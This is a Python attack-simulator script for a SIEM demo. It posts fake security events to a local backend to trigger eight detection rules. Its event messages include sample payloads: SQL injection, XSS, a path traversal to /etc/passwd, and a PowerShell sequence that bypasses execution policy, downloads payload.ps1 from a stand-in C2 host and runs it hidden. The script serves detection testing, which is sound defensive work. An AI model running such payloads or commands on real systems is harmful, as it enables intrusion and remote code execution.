#!/usr/bin/env python3
"""INFERNO - Interactive attack simulator for demos and viva.

Injects realistic security events into the backend so every SIEM correlation
rule (DET-001 ... DET-008) can be triggered on demand, without real attacks.

Interactive menu:      python attack_simulator.py
Run one rule:          python attack_simulator.py --rule DET-002
Run everything:        python attack_simulator.py --all
Fixed attacker IP:     python attack_simulator.py --all --ip 192.168.1.105

By default each run uses a fresh random attacker IP (198.51.100.x, a documentation
range) so a new alert is created every time. The SIEM deduplicates alerts per
IP + rule while an alert is OPEN, so re-running with a fixed IP only alerts again
after you mark the previous alert as Resolved.
"""
import argparse
import random
import sys
import time
from typing import Any, Callable, Dict, Optional

import requests


class Context:
    def __init__(self, backend: str, ip: Optional[str]) -> None:
        self.backend = backend.rstrip("/")
        self.fixed_ip = ip
        self.ip = ip or random_ip()
        self.session = requests.Session()

    def new_ip(self) -> None:
        if not self.fixed_ip:
            self.ip = random_ip()


def random_ip() -> str:
    return f"198.51.100.{random.randint(2, 250)}"


def post_event(ctx: Context, label: str, **fields: Any) -> Optional[Dict[str, Any]]:
    payload = {"observed_at": time.time(), **fields}
    try:
        response = ctx.session.post(f"{ctx.backend}/api/events", json=payload, timeout=5)
    except requests.RequestException as exc:
        print(f"  [x] {label}: cannot reach backend ({exc})")
        return None
    if response.status_code >= 400:
        print(f"  [x] {label}: rejected ({response.status_code}) {response.text[:150]}")
        return None
    data = response.json()
    if data.get("alert_id"):
        print(f"  -> {label}  ==> ALERT CREATED: {data['alert_id']}")
    else:
        print(f"  -> {label}")
    return data


# --------------------------------------------------------------------------
# Scenarios
# --------------------------------------------------------------------------
def sim_ssh(ctx: Context) -> None:
    for i in range(1, 7):
        post_event(
            ctx, f"failed SSH login {i}/6",
            source="auth-log", source_ip=ctx.ip, destination_ip="10.0.0.1",
            protocol="TCP", dest_port=22, event_type="auth_failed", severity="Medium",
            message=f"Failed password for root from {ctx.ip} port {50000 + i * 7} ssh2",
        )
        time.sleep(0.4)


def sim_port_scan(ctx: Context) -> None:
    for port in (22, 80, 443, 3389, 8080):
        post_event(
            ctx, f"probe on port {port}",
            source="attack-simulator", source_ip=ctx.ip, destination_ip="10.0.0.14",
            protocol="TCP", dest_port=port, event_type="port_scan", severity="High",
            message=f"Port scan pattern detected: {ctx.ip} probed port {port} on gateway-01",
        )
        time.sleep(0.3)


def sim_flood(ctx: Context) -> None:
    floods = [
        ("syn_flood", "TCP", 80, "TCP SYN flood: 850 SYN packets without ACK in 5s"),
        ("icmp_flood", "ICMP", None, "ICMP flood: 400 echo requests in 3s"),
        ("udp_flood", "UDP", 53, "UDP flood: 1200 datagrams in 5s"),
    ]
    for event_type, proto, port, message in floods:
        post_event(
            ctx, event_type,
            source="attack-simulator", source_ip=ctx.ip, destination_ip="10.0.0.25",
            protocol=proto, dest_port=port, event_type=event_type, severity="Critical",
            message=message,
        )
        time.sleep(0.4)


def sim_web(ctx: Context) -> None:
    attacks = [
        ("sql_injection", "SQL injection pattern in request to /login.php: ' OR '1'='1"),
        ("xss_attempt", "Cross-site scripting pattern in request to /search?q=<script>alert(1)</script>"),
        ("path_traversal", "Path traversal pattern in request to /download?file=../../etc/passwd"),
    ]
    for event_type, message in attacks:
        post_event(
            ctx, event_type,
            source="waf-gateway", source_ip=ctx.ip, destination_ip="10.0.0.25",
            protocol="TCP", dest_port=80, event_type=event_type, severity="Critical",
            message=message,
        )
        time.sleep(0.4)


def sim_dns(ctx: Context) -> None:
    for sub in ("a3f8c920", "1b7e4d6a", "f9b3c1a2", "7d2e0b55"):
        post_event(
            ctx, f"DNS query {sub}",
            source="dns-server", source_ip=ctx.ip, destination_ip="8.8.8.8",
            protocol="UDP", dest_port=53, event_type="dns_query", severity="Medium",
            message=f"High-entropy subdomain query detected: {sub}.exfil-demo.example",
        )
        time.sleep(0.3)


def sim_powershell(ctx: Context) -> None:
    commands = [
        "powershell.exe -NoProfile -ExecutionPolicy Bypass",
        "Invoke-WebRequest http://malicious-c2.local/payload.ps1",
        "Start-Process -FilePath 'payload.exe' -WindowStyle Hidden",
    ]
    for i, cmd in enumerate(commands, 1):
        post_event(
            ctx, f"PowerShell step {i}/3",
            source="endpoint-agent", source_ip=ctx.ip, destination_ip="10.0.0.5",
            event_type="process_execution", severity="High",
            message=f"Suspicious PowerShell execution [{i}/3]: {cmd}",
        )
        time.sleep(0.5)


def sim_ioc(ctx: Context) -> None:
    for target in ("192.168.1.10", "192.168.1.11", "192.168.1.12"):
        post_event(
            ctx, f"IOC hit towards {target}",
            source="firewall-gw", source_ip=ctx.ip, destination_ip=target,
            protocol="TCP", event_type="ioc_match", severity="Critical",
            message=f"Inbound connection matched known C2 threat intelligence feed IP: {ctx.ip}",
        )
        time.sleep(0.4)


def sim_arp(ctx: Context) -> None:
    post_event(
        ctx, "ARP spoofing",
        source="attack-simulator", source_ip=ctx.ip, destination_ip="192.168.1.1",
        protocol="ARP", event_type="arp_spoof", severity="Critical",
        message=f"ARP spoofing: {ctx.ip} changed from 08:00:27:aa:bb:01 to 08:00:27:cc:dd:02",
        raw_meta={"ip": ctx.ip, "old_mac": "08:00:27:aa:bb:01", "new_mac": "08:00:27:cc:dd:02"},
    )


SCENARIOS: Dict[str, Dict[str, Any]] = {
    "DET-001": {"name": "SSH Brute Force (6 failed logins)", "fn": sim_ssh},
    "DET-002": {"name": "Network Port Scan", "fn": sim_port_scan},
    "DET-003": {"name": "DoS / Traffic Flood (SYN, ICMP, UDP)", "fn": sim_flood},
    "DET-004": {"name": "Web Attack (SQLi, XSS, path traversal)", "fn": sim_web},
    "DET-005": {"name": "DNS Tunnelling / Exfiltration", "fn": sim_dns},
    "DET-006": {"name": "Suspicious PowerShell Execution", "fn": sim_powershell},
    "DET-007": {"name": "C2 / Threat Intel IOC Match", "fn": sim_ioc},
    "DET-008": {"name": "ARP Spoofing", "fn": sim_arp},
}


def run_scenario(ctx: Context, rule_id: str) -> None:
    scenario = SCENARIOS[rule_id]
    print(f"\n[*] {rule_id}: {scenario['name']}  (attacker {ctx.ip})")
    fn: Callable[[Context], None] = scenario["fn"]
    fn(ctx)
    print(f"[+] {rule_id} simulation finished.")


def run_all(ctx: Context) -> None:
    for rule_id in SCENARIOS:
        ctx.new_ip()
        run_scenario(ctx, rule_id)
        time.sleep(0.5)
    print("\n[+] All 8 rules simulated. Check the dashboard / GET /api/alerts.")


def check_backend(ctx: Context) -> bool:
    try:
        ctx.session.get(f"{ctx.backend}/api/dashboard/summary", timeout=3).raise_for_status()
        return True
    except requests.RequestException as exc:
        print(f"[x] Backend not reachable at {ctx.backend}: {exc}")
        print("    Start it first with ./start_inferno.sh (or: python main.py)")
        return False


def menu(ctx: Context) -> None:
    keys = list(SCENARIOS)
    while True:
        print("\n" + "=" * 58)
        print("   INFERNO ATTACK SIMULATOR")
        print("=" * 58)
        for index, rule_id in enumerate(keys, 1):
            print(f"  {index}) {rule_id}  {SCENARIOS[rule_id]['name']}")
        print("  9) Run ALL rules")
        print("  r) New random attacker IP")
        print("  q) Quit")
        print(f"  Current attacker IP: {ctx.ip}" + ("  (fixed)" if ctx.fixed_ip else ""))
        try:
            choice = input("\nSelect > ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if choice in ("q", "quit", "exit", "0"):
            return
        if choice == "9":
            run_all(ctx)
        elif choice == "r":
            ctx.fixed_ip = None
            ctx.ip = random_ip()
            print(f"[*] Attacker IP is now {ctx.ip}")
        elif choice.isdigit() and 1 <= int(choice) <= len(keys):
            run_scenario(ctx, keys[int(choice) - 1])
        else:
            print("[!] Invalid choice.")


def main() -> int:
    parser = argparse.ArgumentParser(description="INFERNO attack simulator")
    parser.add_argument("--backend", default="http://127.0.0.1:8000", help="backend base URL")
    parser.add_argument("--ip", default=None, help="fixed attacker IP (default: random per run)")
    parser.add_argument("--rule", choices=sorted(SCENARIOS), help="run a single rule scenario and exit")
    parser.add_argument("--all", action="store_true", help="run every rule scenario and exit")
    args = parser.parse_args()

    ctx = Context(args.backend, args.ip)
    if not check_backend(ctx):
        return 1

    if args.all:
        run_all(ctx)
    elif args.rule:
        run_scenario(ctx, args.rule)
    else:
        menu(ctx)
    return 0


if __name__ == "__main__":
    sys.exit(main())
